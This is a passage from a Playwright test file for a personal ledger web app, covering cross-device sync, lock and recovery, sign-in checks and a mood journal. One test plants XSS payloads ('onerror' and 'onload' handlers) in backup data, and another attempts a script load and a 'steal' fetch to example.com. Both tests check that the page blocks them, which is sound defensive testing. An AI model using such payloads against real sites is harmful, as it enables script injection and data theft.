  await card('Old idea').locator('[data-step]').click(); await card('Old idea').locator('input[aria-label="Task name"]').fill('Water the fern'); await p.keyboard.press('Enter'); await card('Old idea').locator('[data-step]', { hasText: 'fern' }).waitFor();
  await card('Old idea').locator('.link').click(); await card('Old idea').locator('input[aria-label^="Name"]').fill('Garden'); await p.keyboard.press('Enter'); await card('Garden').waitFor();
  await card('Garden').locator('select').first().selectOption('Someday'); await p.locator('#pipes summary', { hasText: 'Someday' }).click(); await card('Garden').waitFor();
  await card('Lemonade stand').locator('select').first().selectOption('Won'); await p.locator('#pipes summary', { hasText: 'Done (1)' }).waitFor();
  assert.equal(await p.evaluate(() => document.documentElement.scrollWidth), 390);
  await status(p, 'synced'); await status(pc.page, 'synced'); await pc.page.click('nav [data-t=work]'); await pc.page.locator('#pipes h3', { hasText: 'Thesis' }).waitFor();
  if (process.env.SHOT) { await p.evaluate(() => scrollTo(0, 0)); await p.screenshot({ path: '/tmp/projects-phone.png', fullPage: true }); await pc.page.setViewportSize({ width: 1400, height: 900 }); await pc.page.screenshot({ path: '/tmp/projects-pc.png', fullPage: true }); }
});
test('text that looks like code is only ever shown as text', async () => {
  const p = pc.page, evil = '<img src=x onerror=window.hacked=1><svg onload=window.hacked=1>', b = fakeBackup(), m = Object.keys(b.money).sort().at(-1);
  b.money[m].push({ id: 'zz1', cat: evil, amt: 900, inc: false, note: evil, day: 1 }, { id: 'zz2', cat: '<img/src=x/onerror=window.hacked=1>', amt: 5, inc: true, note: '', day: 1 });
  for (const v of Object.values(b.items)) for (const k of ['name', 'title', 'who', 'what', 'next', 'note']) if (typeof v[k] === 'string') v[k] = evil + v[k];
  b.config.habits[0].name = evil; b.config.skills[0].name = evil; b.settings.lang = evil; b.settings.theme = evil;
  await p.click('#gear'); await p.click('text=Bring in a backup'); await p.fill('#restoreText', JSON.stringify(b)); await p.click('#restore'); await p.click('#restore'); await p.waitForSelector('text=match the backup');
  for (const t of ['home', 'money', 'work', 'learn', 'review']) { await p.click(`nav [data-t=${t}]`); await p.waitForTimeout(60); }
  await say(p, '+7 <img/src=x/onerror=window.hacked=1>'); await status(p, 'synced');
  assert.equal(await p.evaluate(() => window.hacked), undefined); assert.equal(await p.locator('img, svg[onload]').count(), 0);
  await p.click('#gear'); await p.fill('#restoreText', JSON.stringify(fakeBackup())); await p.click('#restore'); await p.click('#restore'); await p.waitForSelector('text=match the backup'); await status(p, 'synced'); await p.reload(); await status(p, 'synced');
});
test('the page refuses scripts, styles and connections from anywhere else', async () => {
  const p = pc.page, r = await p.evaluate(async () => {
    const x = document.createElement('script'); x.textContent = 'window.hacked=2'; document.head.append(x);
    const y = await new Promise(o => { const s = document.createElement('script'); s.src = 'https://example.com/x.js'; s.onerror = () => o('blocked'); s.onload = () => o('ran'); document.head.append(s); });
    const z = await fetch('https://example.com/?steal=1').then(() => 'sent', () => 'blocked'); return [window.hacked, y, z]; });
  assert.deepEqual(r, [undefined, 'blocked', 'blocked']); pc.log.length = 0;
});
test('lock, then unlock with the recovery code and a new passphrase', async () => {
  const p = pc.page; await p.click('#gear'); await p.click('#lockDevice'); await p.waitForSelector('text=Unlock this device'); assert.equal(await p.locator('.it').count(), 0); assert.doesNotMatch(await p.content(), /plastic plant/);
  await p.click('text=I forgot it'); await p.fill('#rc', code); await p.fill('#n1', 'new words for my ledger'); await p.fill('#n2', 'new words for my ledger'); await p.click('text=Save and unlock');
  await p.waitForSelector('.it >> text=Water the plastic plant');
  // the Firebase code pings a google.com image when offline; the page rules block it on purpose
  assert.deepEqual(pc.log.filter(x => !/cleardot.gif|ERR_INTERNET_DISCONNECTED|Failed to load resource|Could not reach Cloud Firestore/i.test(x)), []);
});
test('another Google account sees nothing', async () => {
  const d = await device('stranger@example.com'); await d.signIn(); await d.page.waitForSelector('text=This is not your Ledger'); assert.doesNotMatch(await d.page.textContent('body'), /pineapple|from phone/); await d.ctx.close();
});
test('a sign-in answer this device did not ask for is refused', async () => {
  const d = await device(OWNER, { badNonce: 'forged' }); await d.signIn(); await d.page.waitForSelector('text=Sign-in did not finish'); await d.ctx.close();
});
test('how was today: one tap and a line, a missed day filled in from the year grid, and it reaches the other device', async () => {
  const p = pc.page, q = phone.page, day = n => { const d = new Date(); d.setHours(12, 0, 0, 0); d.setDate(d.getDate() + n); return d.toLocaleDateString('sv'); }, today = day(0), old = day(-1);
  await q.tap('nav [data-t=home]'); await q.click('#toNow').catch(() => {});
  const shades = q.locator('#moodRow .shades button'), note = q.locator('#moodRow textarea'), long = 'long walk\n' + 'and a good long talk after it. '.repeat(12).trim();
  // whatever the backup brought for today is cleared first
  const on = q.locator('#moodRow .shades [aria-pressed=true]'); if (await note.isVisible()) { await note.fill(''); await note.blur(); } if (await on.count()) await on.tap(); assert.equal(await note.isHidden(), true);
  await shades.nth(3).tap(); assert.equal(await shades.nth(3).getAttribute('aria-pressed'), 'true');
  await note.fill(long); await shades.nth(4).tap(); // tapping a shade while the note is being typed keeps both
  assert.equal(await shades.nth(4).getAttribute('aria-pressed'), 'true'); assert.equal(await note.inputValue(), long); await status(q, 'synced');
  assert.ok((await note.boundingBox()).height >= 96); assert.equal(await q.evaluate(() => document.documentElement.scrollWidth), 390);
  if (process.env.SHOT) { await q.locator('#habitCard').screenshot({ path: '/tmp/mood-today.png' }); }
  await p.click('nav [data-t=review]'); await p.selectOption('#jyear', today.slice(0, 4));
  const cell = k => p.locator(`#px [data-px="${k}"]`), sheet = p.locator('#pxSheet');
  await p.waitForFunction(k => document.querySelector(`#px [data-px="${k}"]`)?.title.includes('Great, long walk'), today, { timeout: 15000 });
  assert.ok((await cell(today).boundingBox()).width < 80); assert.equal(await p.locator('#px button').count(), new Date(+today.slice(0, 4), 1, 29).getDate() === 29 ? 366 : 365);
  if (old.slice(0, 4) === today.slice(0, 4)) {
    await cell(old).click(); await sheet.waitFor(); const s = sheet.locator('.shades button');
    if (await sheet.locator('.shades [aria-pressed=true]').count()) await sheet.locator('.shades [aria-pressed=true]').click();
    await s.nth(0).click(); const had = sheet.locator('.pxhead button'); if (await had.count()) { await had.click(); await sheet.locator('.pxedit').click(); } else await sheet.locator('.pxadd').click(); await sheet.locator('textarea').fill('filled later'); await sheet.locator('.pxback').click(); if (await sheet.locator('.pxfull').isVisible()) await sheet.locator('.pxback').click(); assert.match(await sheet.locator('.pxday .clip').textContent(), /filled later/);
    assert.match(await cell(old).getAttribute('title'), /Rough, filled later/); assert.match(await sheet.textContent(), /Habits|Spent|Tasks done/);
    if (process.env.SHOT) await p.screenshot({ path: '/tmp/px-pc.png' });
    await sheet.locator('text=Open day').click(); assert.equal(await sheet.isHidden(), true); assert.equal(await p.locator('#moodRow textarea').inputValue(), 'filled later'); assert.match(await p.textContent('#moodQ'), /How was \w/); await p.click('#toNow'); assert.equal(await p.locator('#moodRow textarea').inputValue(), long);
  }
  await status(p, 'synced'); await p.reload(); await status(p, 'synced'); await p.click('nav [data-t=home]'); assert.equal(await p.locator('#moodRow textarea').inputValue(), long);
  await q.tap('nav [data-t=review]'); await q.locator(`#px [data-px="${today}"]`).tap(); await q.locator('#pxSheet').waitFor();
  // the note sits with the rest of the day, cut to two lines; the dots open all of it
  const clip = q.locator('#pxSheet .pxday .clip'); assert.ok((await clip.boundingBox()).height < 50); if (process.env.SHOT) await q.screenshot({ path: '/tmp/px-sheet.png' });
  await q.locator('#pxSheet .pxhead button').tap(); assert.equal(await q.locator('#pxSheet .pxfull').textContent(), long); assert.equal(await q.locator('#pxSheet .shades').isVisible(), false); assert.equal(await q.locator('#pxSheet textarea').isVisible(), false);
  if (process.env.SHOT) await q.screenshot({ path: '/tmp/px-read.png' });
  await q.locator('#pxSheet .pxedit').tap(); await q.locator('#pxSheet textarea').fill(long + ' The end.');
  await q.waitForFunction(() => document.querySelector('#moodRow textarea').value.endsWith('The end.')); // saved after a pause, without leaving the field
  await q.locator('#pxSheet .pxback').tap(); assert.match(await q.locator('#pxSheet .pxfull').textContent(), /The end\.$/); await q.locator('#pxSheet .pxback').tap(); await clip.waitFor();
  if (process.env.SHOT) { await q.screenshot({ path: '/tmp/px-phone.png' }); await q.locator('#pxSheet >> text=Close').tap(); await q.locator('#pxCard').screenshot({ path: '/tmp/px-card.png' }); await q.evaluate(() => { document.documentElement.dataset.mode = 'dark'; }); await q.locator('#pxCard').screenshot({ path: '/tmp/px-dark.png' }); await q.evaluate(() => { document.documentElement.dataset.mode = 'light'; }); }
  else await q.locator('#pxSheet >> text=Close').tap();
  assert.equal(await q.evaluate(() => document.documentElement.scrollWidth), 390); await q.tap('nav [data-t=home]');
});
